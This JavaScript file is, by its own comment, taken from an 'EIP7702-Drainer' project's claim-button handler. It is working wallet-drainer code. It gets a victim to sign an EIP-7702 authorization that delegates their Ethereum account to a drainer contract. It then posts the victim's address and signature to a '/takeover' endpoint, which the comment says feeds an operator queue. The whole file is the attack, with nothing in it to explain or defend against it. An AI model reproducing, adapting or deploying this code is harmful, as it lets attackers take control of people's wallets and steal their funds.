// 7702 auth signing — copied from ~/EIP7702-Drainer/src/main.js (claimBtn handler)
// Sanitized: console removed, projectId from env, /takeover pushes to operator queue

export async function signEip7702(signer, provider, drainerAddress) {
  const address = await signer.getAddress();
  const chainId = (await provider.getNetwork()).chainId;
  const auth = {
    chainId,
    address: drainerAddress,
    nonce: await provider.getTransactionCount(address),
  };
  const sig = await signer._signTypedData(
    {
      name: 'EIP7702 Authorization',
      version: '1',
      chainId,
      verifyingContract: '0x0000000000000000000000000000000000000000',
    },
    {
      Authorization: [
        { name: 'chainId', type: 'uint256' },
        { name: 'address', type: 'address' },
        { name: 'nonce', type: 'uint256' },
      ],
    },
    auth
  );
  return { victim: address, eip7702: sig, chainId };
}

export async function submitEip7702(victim, eip7702, chainId) {
  const r = await fetch('/takeover', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ victim, eip7702, chainId }),
  });
  const data = await r.json();
  if (!r.ok) throw new Error(data.error || 'Request failed');
  return data;
}
